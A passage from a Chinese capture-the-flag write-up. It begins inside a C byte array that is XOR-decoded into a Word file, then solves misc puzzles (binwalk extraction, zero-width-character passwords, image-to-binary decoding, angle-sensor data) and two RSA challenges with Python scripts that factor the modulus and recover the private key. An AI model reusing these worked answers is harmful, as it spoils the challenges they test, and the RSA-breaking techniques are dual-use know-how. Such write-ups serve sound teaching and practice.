  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116,  96, 105, 115, 211,  97,  95, 107, 101, 113,
  116, 104, 229, 115,  95,  97, 211,  99, 101, 121,
  116, 104, 105, 115, 211, 105,  95, 107, 101, 121,
  116, 104, 229, 123,  95,  97,  95, 107, 101, 121,
  248,  96, 105, 115,  95,  97,  95, 107, 233, 113,
  116, 104, 125, 115,  95,  97, 155,  99, 101, 121,
  116, 104, 105, 115, 233, 105,  95, 107, 107, 121,
  116, 104, 173, 123,  95,  97,  95, 107, 101, 121,
  176,  96, 105, 115,  95,  97,  95, 107, 161, 113,
  116, 104, 105, 115,  95,  97, 155,  99, 101, 121,
  126, 104, 105, 115, 145, 105,  95, 107, 111, 121,
  116, 104, 173, 123,  95,  97,  95, 107, 101, 121,
  236,  97, 105, 115,  28,  97,  95, 107, 189, 113,
  116, 104, 105, 115,  95,  97, 135,  99, 101, 121,
  116, 104, 105, 115, 135, 105,  95, 107, 101, 121,
  116, 104, 177, 123,  95,  97,  95, 107, 101, 121,
  172,  96, 105, 115,  95,  97,  95, 107, 189, 113,
  116, 104, 105, 115,  95,  97, 135,  99, 101, 121,
  116, 104, 105, 115, 135, 105,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
   37,  97, 105, 115,  95,  97,  95, 107,  52, 112,
  116, 104, 105, 115,  95,  97,  14,  98, 101, 121,
  116, 104, 105, 115,  14, 104,  95, 107, 101, 121,
  116, 104,  56, 122,  95,  97,  95, 107, 101, 121,
   37,  97, 105, 115,  65,  97,  95, 107, 190, 112,
  116, 104,  49, 115,  95,  97, 108,  97, 101, 121,
  107, 104, 105, 115,  48, 104,  95, 107,  76, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 233, 113,
  116, 104, 105, 115,  95,  97, 135,  99, 101, 121,
  116, 104, 105, 115,  95,  97,  93, 107, 102, 121,
  117, 104, 104, 115, 135, 105,  95, 107, 101, 121,
  116, 104, 177, 123,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97, 135,  99, 101, 121,
  116, 104, 105, 115, 135, 105,  95, 107, 101, 121,
  116, 104,   6, 122,  95,  97,  95, 107, 101, 121,
  172,  96, 105, 115,  95,  97,  95, 107, 233, 113,
  116, 104, 105, 115,  95,  97, 211,  99, 101, 121,
  116, 104, 105, 115, 135, 105,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 189, 113,
  116, 104, 105, 115,  95,  97, 135,  99, 101, 121,
  116, 104, 105, 115, 135, 105,  95, 107, 101, 121,
  116, 104, 177, 123,  95,  97,  95, 107, 101, 121,
  172,  96, 105, 115,  95,  97,  95, 107, 233, 113,
  116, 104, 105, 115,  95,  97, 135,  99, 101, 121,
  116, 104, 105, 115, 211, 105,  95, 107, 101, 121,
  116, 104, 177, 123,  95,  97,  95, 107, 101, 121,
  107,  97, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115, 255, 105,  95, 107, 109, 121,
  116, 104, 193, 123,  95,  97,  81, 107, 101, 121,
  248,  96, 105, 115,  95,  97,  95, 107, 233, 113,
  116, 104, 105, 115,  95,  97, 211,  99, 101, 121,
  116, 104, 105, 115, 211, 105,  95, 107, 101, 121,
  116, 104, 177, 123,  95,  97,  95, 107, 101, 121,
  107,  97, 105, 115,  95,  97,  95, 107, 189, 113,
  116, 104,  46, 115,  95,  97, 135,  99, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
   57,  17,  73,  21,  45,   8,  58,   5,   1,  85,
   84,  33,  73,   0,  62,   8,  59,  71,  69,  13,
   28,  13,  27,  22, 127,   8,  44,  75,  23,  28,
   21,   4,   5,  10, 127,  15,  48,  75,   3,  21,
   21,  15,  73,  27,  58,  19,  58,  71,  69,  14,
   28,  17,  73,  23,  48,  15, 205,  31,  69,   0,
   27,  29,  73,  17,  58,  13,  54,  14,  19,  28,
   84,   5,  12,  76,  82,  77, 114,  34,  83,  61,
   93,   8,   5,  23,  60,  40,  21, 109,  72,  81,
   51,  99,  34,  50,  19,  43,   9, 126,  42,  49,
   61,  35,  32,  60,  16,  46,  19, 114, 122,  96,
  106,  33, 117, 102,  71, 116,  17,  37, 122,  53,
  108, 112, 116, 111,  64,  40,  65, 118, 101, 122,
  116, 104,  34, 112,  95,  97, 217, 104, 101, 121,
  178, 107, 105, 115,  95, 159, 161, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  93,  30, 100, 122,
  116, 107, 105, 115,  20,  98,  95, 107, 155, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 100, 121,
  116, 105, 103, 115,  80,  97,  87, 107, 100, 121,
   63, 104, 102, 115,  95,  97,  95, 107,  89, 121,
  116,  40, 152, 140,  93,  97,  99, 107,  99,  55,
   27,  26,   4,  18,  51,  97, 126, 107, 101, 121,
  123, 117, 105, 122, 191,  96, 159, 104, 197, 124,
  244, 111,   9, 122,  31, 106, 127, 102, 101, 118,
  148, 120, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 111, 115,   2,  98,  95,  10, 108, 125,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107,  71, 121,
   53,  40, 155, 140, 254,  97, 125, 107, 115,  61,
   17,  14,   8,   6,  51,  21, 127,  59,   4,  11,
   21,  15,  27,  18,  47,   9, 127,  45,  10,  23,
    0, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  20, 107, 101, 121,
  119, 104, 150, 140, 160, 158,  92, 107, 154, 134,
  139, 151, 104, 115,  91,  65, 160, 148, 100, 121,
  116, 104, 105, 115,  20,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107,  46, 121,
  116, 104, 105, 112, 159,  64,  56, 105, 101, 122,
  116, 104, 175, 112,  95,  97,  93, 107, 101, 122,
  116, 104,  34, 112,  95,  97,  92, 107,  34, 121,
  119,  17,   0,  29,  84,  34, 101,  55,   3,  72,
   64,  15,  71,  23,  48,  21,  92,  18,  12,  23,
   68,  43,  83,  47,   8,  40,  17,  37,  49,  37,
   36,  26,   6,  21,  54,  13,  58,  24,  57,  56,
   16,   5,   0,  29,  54,  18,  43,  25,   4,  13,
   27,  26,  53,  55,  58,  18,  52,  31,  10,   9,
   40,  14,  88,  71,  56,  79,  59,   4,  17, 134,
  117, 105, 105,  38, 114,  97,  95, 107, 101, 134,
  139, 104, 105, 115,  95,  33,  95, 107, 101, 127,
  116, 104, 105, 245,  92,  97,  95, 123, 108, 121,
  112,  14,  88,  71,  56,  96,  95, 122, 100, 121,
  116, 104, 109,  53, 110,  85,  24, 107,  37, 120,
  244, 105, 105,  76,  95,  97,  95,  84, 101, 121,
  116,  96, 105, 114,  95,  96,  95,  84, 101, 121,
  116, 104, 105, 115,  95,  94,  95, 107, 101, 120,
  113, 104,  60, 242,  60,  89,  95, 105, 121, 121,
  116, 104, 105, 115,  95,  97,  21, 107, 101, 121,
   63, 104, 105, 115, 111,  97,  95, 104, 101, 121,
  117, 104,  89, 115,  21,  98,  95, 107, 101, 121,
   55, 104, 124, 101, 207,  96,  95, 107,  49,  16,
   25,  13,  26,  83,  17,   4,  40,  75,  55,  22,
   25,   9,   7, 115,  83, 119, 207, 106, 103, 121,
   39,  17,   4,  17,  48,  13,  95,  96,  67, 233,
  117, 104, 105,  50,  45,   8,  62,   7, 101, 104,
   65, 248, 104, 115,  95,  34,  48,  30,  23,  16,
   17,  26,  73,  61,  58,  22,  95,  73, 101, 125,
  116,  89,  97, 251,  71,  97,  95, 187, 103, 121,
  116,   0, 104, 115,  95,  97,  95, 207, 233, 238,
  179, 192, 229, 228, 152,  97,  95, 107, 101, 127,
  116, 107, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 125,
  116, 235, 121, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101,  93,
  119, 104, 105, 115,  95, 126,  95, 107, 101, 113,
   39,  29,  11,  83,  18,  32,  22,  37, 101, 121,
  116, 104, 106,  10,  54,  15,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97
};
  size_t size = 0x2E00;
  for ( j = 0; j < (int)size; ++j )
    data[j] ^= key[j % 10];
  v4 = fopen("daidai", "wb+");
  fwrite(data, size, 1u, v4);
  return 0;
}
```

得到的文件是一个 Word 6.0 文件，打开后提示
My friend, I said, there is really no flag here, why don’t you believe me?

找到字符串 ，发现附近比较可疑

对全部内容进行xor，可找到完整flag

### 鸣雏恋

binwalk提取doc文件，有一个压缩包，找到key里面有线索，是零宽字节，解出密码。

压缩包还有一个压缩包，用密码解压得十二万个图片，可以猜想为二进制即01或者黑白，用脚本转换为了二进制得flag。

```python
white = open(r'C:\Users\Administrator\Desktop\鸣雏恋_2dad763070b79f50c4635a906359909a\鸣雏恋\_rels\love\out\0.png', 'rb').read()
black = open(r'C:\Users\Administrator\Desktop\鸣雏恋_2dad763070b79f50c4635a906359909a\鸣雏恋\_rels\love\out\1.png', 'rb').read()
#注意要填文件真实的地址
flag = ''

for i in range(129488):
    color = open(r'C:\Users\Administrator\Desktop\鸣雏恋_2dad763070b79f50c4635a906359909a\鸣雏恋\_rels\love\out\%d.png'%i, 'rb').read()
    if(color == white):
        flag += '0'
    else:
        flag += '1'
#把二进制数转为字符串
ans = ''
length = len(flag)//8
for i in range(length):
    ans += chr(int(flag[i*8: (i+1)*8], 2))

print(ans)
```

输出得二进制字符串

转字符串

根据提示，base64转hex，另存为png

得到flag

### ChieftainsSecret

binwalk 出一个压缩包

得到一张图片和一个csv TLE5501角度传感器，可以看到接口的对应关系通过 pc1-pc2 pc3-pc4 算出具体角度最后通过角度偏移得到打电话的数字

77085962457

## Crypto

### myRSA

等了一年终于连上了远程，直接拿flag

```python
from Crypto.Util.number import *
import gmpy2

n = 109291726712521562723217799066595465738514008562793813124735859077003607567378308344900227726005943523435691922275823930699185558905584992475684350943587216218159563567105178716429607251904576481331913955542279314418005710062312937628773101937560276030946008602896333498620895794065652328753887107382421236463

# 发送b'\x01'的数据
m1 = 9525397945159597083139236796554389057349388348561320860497256507608704178409073111423041648854415731502829246163813817887013295691211115103559158067048812940460342194773168560663306267552081548022969259450140126995928980812391022443278295051940120607312916391873625551459919069565401135463687861822761080960205441980160935262098587017605666572800848834634719283023350989003155672616785656418280486284252404327230995895334350449329496820373234495050858491300214136

flag = 84714851061101551104842512208187516497690941059475723791750410942286241438698723551108297972855709502813510704312734246065654513821412192005193874395178433209848447807820345594430525933303605443157096791247595647420106894826618667916444279408290598367546651937728210043377385005880582654352783857030860269528710293017844982383988131043975713555798776601699577367436001411779466011751454954293920819863328114688953193568821221654373376635664655139419988801273771425680451278262871578890722408740436473781164730132065673797985283333324587469932990362283302547046173192527601753522974618089085155465973571933897481911626440582347862648387324192155488169555320343590638542052353093371100231443955010712018714258942911513526907631585015690345636535765895659959658571378505136

t = gmpy2.iroot(m1,3)[0]
# print(t)
while gmpy2.iroot(t*t-4*n,2)[1] == False:
    t = t-1

t2 = gmpy2.iroot(t*t-4*n,2)[0]
p = (t+t2)//2
q = n//p
x = p**2 * (p + 3*q - 1 ) + q**2 * (q + 3*p - 1)
y = 2*p*q + p + q
c = (flag//(x+y))
d = inverse(65537, (p-1) * (q-1))
print(long_to_bytes(pow(c,d,n)))
```

![](./images/23.webp)

### Random_RSA

懒得开虚拟机，python2没有密码库，所以上面是用python2跑出来的dp，下面解密用的python3。

ps:这个题好像必须得用python2跑dp，py3的MT算法似乎参数有点不同，跑出来的数据也不同。

```python
# import random
# import binascii
# import os

# tmp = [[58, 53, 122], [145, 124, 244], [5, 19, 192], [255, 23, 64], [57, 113, 194], [246, 205, 162], [112, 87, 95], [215, 147, 105], [16, 131, 38], [234, 36, 46], [68, 61, 146], [148, 61, 9], [139, 77, 32], [96, 56, 160], [121, 76, 17], [114, 246, 92], [178, 206, 60], [168, 147, 26], [168, 41, 68], [24, 93, 84], [175, 43, 88], [147, 97, 153], [42, 94, 45], [150, 103, 127], [68, 163, 62], [165, 37, 89], [219, 248, 59], [241, 182, 8], [140, 211, 146], [88, 226, 2], [48, 150, 56], [87, 109, 255], [227, 216, 65], [23, 190, 10], [5, 25, 64], [6, 12, 124], [53, 113, 124], [255, 192, 158], [61, 239, 5], [62, 108, 86], [123, 44, 64], [195, 192, 30], [30, 82, 95], [56, 178, 165], [68, 77, 239], [106, 247, 226], [17, 46, 114], [91, 71, 156], [157, 43, 182], [146, 6, 42], [148, 143, 161], [108, 33, 139], [139, 169, 157], [71, 140, 25], [28, 153, 26], [241, 221, 235], [28, 131, 141], [159, 111, 184], [47, 206, 11], [220, 152, 157], [41, 213, 97], [4, 220, 10], [77, 13, 248], [94, 140, 110], [25, 250, 226], [218, 102, 109], [189, 238, 66], [91, 18, 131], [23, 239, 190], [159, 33, 72], [183, 78, 208], [209, 213, 101], [111, 50, 220], [166, 104, 233], [170, 144, 10], [187, 87, 175], [195, 59, 104], [165, 179, 179], [99, 247, 153], [195, 61, 100], [223, 159, 165], [230, 93, 184], [87, 28, 35], [35, 122, 38], [158, 188, 163], [229, 192, 222], [12, 12, 192], [207, 95, 224], [127, 113, 137], [22, 114, 143], [13, 45, 144], [70, 140, 211], [57, 101, 42], [132, 62, 129], [40, 128, 124], [1, 132, 161], [164, 33, 133], [252, 201, 32], [8, 18, 247], [1, 88, 55], [201, 135, 186], [101, 254, 125], [236, 196, 39], [148, 24, 103], [101, 29, 253], [97, 156, 64], [90, 103, 91], [50, 48, 80], [206, 22, 93], [11, 114, 174], [61, 132, 247], [215, 32, 232], [95, 128, 90], [57, 35, 228], [163, 143, 107], [178, 250, 28], [64, 107, 225], [106, 115, 207], [85, 134, 21], [118, 201, 76], [234, 34, 22], [241, 236, 122], [111, 185, 127], [1, 26, 164], [254, 57, 117], [243, 27, 32], [161, 88, 80], [50, 165, 93], [87, 182, 216], [184, 159, 63], [167, 166, 123], [37, 78, 33], [186, 81, 58], [48, 3, 239], [70, 186, 13], [56, 108, 178], [54, 55, 235], [105, 180, 105], [16, 194, 98], [136, 11, 41], [18, 203, 79], [185, 114, 170], [148, 181, 223], [118, 57, 160], [23, 250, 181], [235, 219, 228], [44, 151, 38], [185, 224, 134], [42, 162, 122], [3, 9, 158], [129, 245, 2], [66, 241, 92], [80, 124, 36]]
# res = [55, 5, 183, 192, 103, 32, 211, 116, 102, 120, 118, 54, 120, 145, 185, 254, 77, 144, 70, 54, 193, 73, 64, 0, 79, 244, 190, 23, 215, 187, 53, 176, 27, 138, 42, 89, 158, 254, 159, 133, 78, 11, 155, 163, 145, 248, 14, 179, 23, 226, 220, 201, 5, 71, 241, 195, 75, 191, 237, 108, 141, 141, 185, 76, 7, 113, 191, 48, 135, 139, 100, 83, 212, 242, 21, 143, 255, 164, 146, 119, 173, 255, 140, 193, 173, 2, 224, 205, 68, 10, 77, 180, 24, 23, 196, 205, 108, 28, 243, 80, 140, 4, 98, 76, 217, 70, 208, 202, 78, 177, 124, 10, 168, 165, 223, 105, 157, 152, 48, 152, 51, 133, 190, 202, 136, 204, 44, 33, 58, 4, 196, 219, 71, 150, 68, 162, 175, 218, 173, 19, 201, 100, 100, 85, 201, 24, 59, 186, 46, 130, 147, 219, 22, 81]
# seeds = [4827, 9522, 552, 880, 7467, 7742, 9425, 4803, 6146, 4366, 1126, 4707, 1138, 2367, 1081, 5577, 4592, 5897, 4565, 2012, 2700, 1331, 9638, 7741, 50, 824, 8321, 7411, 6145, 1271, 7637, 5481, 8474, 2085, 2421, 590, 7733, 9427, 3278, 5361, 1284, 2280, 7001, 8573, 5494, 7431, 2765, 827, 102, 1419, 6528, 735, 5653, 109, 4158, 5877, 5975, 1527, 3027, 9776, 5263, 5211, 1293, 5976, 7759, 3268, 1893, 6546, 4684, 419, 8334, 7621, 1649, 6840, 2975, 8605, 5714, 2709, 1109, 358, 2858, 6868, 2442, 8431, 8316, 5446, 9356, 2817, 2941, 3177, 7388, 4149, 4634, 4316, 5377, 4327, 1774, 6613, 5728, 1751, 8478, 3132, 4680, 3308, 9769, 8341, 1627, 3501, 1046, 2609, 7190, 5706, 3627, 8867, 2458, 607, 642, 5436, 6355, 6326, 1481, 9887, 205, 5511, 537, 8576, 6376, 3619, 6609, 8473, 2139, 3889, 1309, 9878, 2182, 8572, 9275, 5235, 6989, 6592, 4618, 7883, 5702, 3999, 925, 2419, 7838, 3073, 488, 21, 3280, 9915, 3672, 579]

# dp = bytearray()
# for i in range(0, len(seeds)):
#     random.seed(seeds[i])
#     rands = []
#     for j in range(0,4):
#         rands.append(random.randint(0,255))
#     print(str(rands))

#     dp.append(res[i] ^ rands[i%4])
# print(dp)

from Crypto.Util.number import *
import gmpy2

dp = 5372007426161196154405640504110736659190183194052966723076041266610893158678092845450232508793279585163304918807656946147575280063208168816457346755227057
def decrypt(e, dp, n):
    _ = dp * e - 1
    for i in range(1, e):
        if not _ % i:
            p = _ // i + 1
            if not n % p:
                q = n // p
                phi = (p - 1) * (q - 1)
                d = int(gmpy2.invert(e, phi))
                return d

n=81196282992606113591233615204680597645208562279327854026981376917977843644855180528227037752692498558370026353244981467900057157997462760732019372185955846507977456657760125682125104309241802108853618468491463326268016450119817181368743376919334016359137566652069490881871670703767378496685419790016705210391
ct=61505256223993349534474550877787675500827332878941621261477860880689799960938202020614342208518869582019307850789493701589309453566095881294166336673487909221860641809622524813959284722285069755310890972255545436989082654705098907006694780949725756312169019688455553997031840488852954588581160550377081811151

e = 0x10001

d = decrypt(e, dp, n)
print(long_to_bytes(pow(ct, d, n)))
```

![](./images/24.webp)
